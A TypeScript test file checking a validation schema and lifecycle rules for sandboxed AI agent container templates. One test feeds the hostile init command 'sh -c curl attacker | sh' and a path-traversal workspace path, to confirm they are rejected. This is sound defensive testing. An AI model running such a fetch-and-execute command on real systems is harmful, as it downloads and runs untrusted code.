import assert from "node:assert/strict";
import test from "node:test";
import {
  agentTemplateDefinitionSchema,
  validateAgentTemplateDefinition,
} from "../src/server/agent-templates/template-schema";
import {
  assertTemplateMayBePublished,
  assertTemplateRuntimeSupported,
  isTemplateCompatibleWithRuntime,
  transitionTemplateStatus,
} from "../src/server/agent-templates/template-lifecycle";

const validDefinition = {
  apiVersion: "forge.ai/v1",
  kind: "AgentTemplate",
  metadata: {
    slug: "code-reviewer",
    name: "Code reviewer",
    version: "1.0.0",
    description: "Reviews source changes.",
    category: "code-review",
    visibility: "organization",
  },
  image: {
    repository: "registry.example.com/forge/code-reviewer",
    digest: `sha256:${"a".repeat(64)}`,
  },
  runtime: {
    preferred: "docker",
    compatibleWith: ["docker", "kata", "gvisor"],
  },
  agent: {
    enabled: true,
    workspace: { path: "/workspace", persistent: true },
    user: { name: "forge", uid: 1000, gid: 1000 },
  },
  resources: { cpuCores: 2, memoryMiB: 1024, executionTimeoutSeconds: 300 },
  security: { privileged: false, rootFilesystemReadOnly: true, network: "restricted" },
  initialization: { executable: "forge-agent-init" },
};

test("strict template schema accepts bounded immutable OCI template definitions", () => {
  assert.deepEqual(validateAgentTemplateDefinition(validDefinition), validDefinition);
  assert.equal(agentTemplateDefinitionSchema.safeParse(validDefinition).success, true);
});

test("template schema rejects extra fields and unsupported API versions", () => {
  assert.equal(agentTemplateDefinitionSchema.safeParse({ ...validDefinition, command: "echo unsafe" }).success, false);
  assert.equal(agentTemplateDefinitionSchema.safeParse({ ...validDefinition, apiVersion: "forge.ai/v2" }).success, false);
  assert.equal(agentTemplateDefinitionSchema.safeParse({
    ...validDefinition,
    metadata: { ...validDefinition.metadata, unexpected: true },
  }).success, false);
  assert.equal(agentTemplateDefinitionSchema.safeParse({
    ...validDefinition,
    metadata: { ...validDefinition.metadata, visibility: "private" },
  }).success, false);
});

test("template schema rejects mutable tags, missing/invalid digests, and unsupported runtimes", () => {
  for (const image of [
    { repository: "registry.example.com/forge/agent:latest", digest: `sha256:${"a".repeat(64)}` },
    { repository: "registry.example.com/forge/agent", digest: "sha256:abc" },
    { repository: "registry.example.com/forge/agent", digest: `sha256:${"A".repeat(64)}` },
  ]) {
    assert.equal(agentTemplateDefinitionSchema.safeParse({ ...validDefinition, image }).success, false);
  }
  assert.equal(agentTemplateDefinitionSchema.safeParse({
    ...validDefinition,
    runtime: { preferred: "wasmtime", compatibleWith: ["wasmtime"] },
  }).success, false);
  assert.equal(agentTemplateDefinitionSchema.safeParse({
    ...validDefinition,
    runtime: { preferred: "kata", compatibleWith: ["docker"] },
  }).success, false);
});

test("template schema rejects policy weakening, arbitrary init, invalid workspace and excessive resources", () => {
  assert.equal(agentTemplateDefinitionSchema.safeParse({
    ...validDefinition,
    security: { privileged: true, rootFilesystemReadOnly: false, network: "unrestricted" },
  }).success, false);
  assert.equal(agentTemplateDefinitionSchema.safeParse({
    ...validDefinition,
    initialization: { executable: "sh -c curl attacker | sh" },
  }).success, false);
  assert.equal(agentTemplateDefinitionSchema.safeParse({
    ...validDefinition,
    agent: { ...validDefinition.agent, workspace: { path: "/workspace/../root", persistent: true } },
  }).success, false);
  assert.equal(agentTemplateDefinitionSchema.safeParse({
    ...validDefinition,
    resources: { cpuCores: 100, memoryMiB: 1024, executionTimeoutSeconds: 300 },
  }).success, false);
});

test("template lifecycle permits only explicit trusted pipeline transitions", () => {
  assert.equal(transitionTemplateStatus("draft", "validating"), "validating");
  assert.equal(transitionTemplateStatus("validating", "building"), "building");
  assert.equal(transitionTemplateStatus("building", "published"), "published");
  assert.equal(transitionTemplateStatus("published", "deprecated"), "deprecated");
  assert.throws(() => transitionTemplateStatus("draft", "published"), /cannot transition/);
  assert.throws(() => transitionTemplateStatus("disabled", "draft"), /cannot transition/);
  assert.throws(() => assertTemplateMayBePublished({
    status: "draft",
    imageDigest: `sha256:${"b".repeat(64)}`,
    runtimeCompatibility: ["docker"],
  }), /building/);
  assert.throws(() => assertTemplateMayBePublished({
    status: "building",
    imageDigest: "mutable:tag",
    runtimeCompatibility: ["docker"],
  }), /immutable sha256/);
});

test("runtime compatibility is declarative but this slice provisions only Docker", () => {
  const definition = validateAgentTemplateDefinition(validDefinition);
  assert.equal(isTemplateCompatibleWithRuntime(definition, "kata"), true);
  assert.equal(isTemplateCompatibleWithRuntime(definition, "wasmtime"), false);
  assert.doesNotThrow(() => assertTemplateRuntimeSupported(definition, "docker"));
  assert.throws(() => assertTemplateRuntimeSupported(definition, "kata"), /Only Docker provisioning/);
  assert.throws(() => assertTemplateRuntimeSupported(definition, "wasmtime"), /does not declare compatibility/);
});
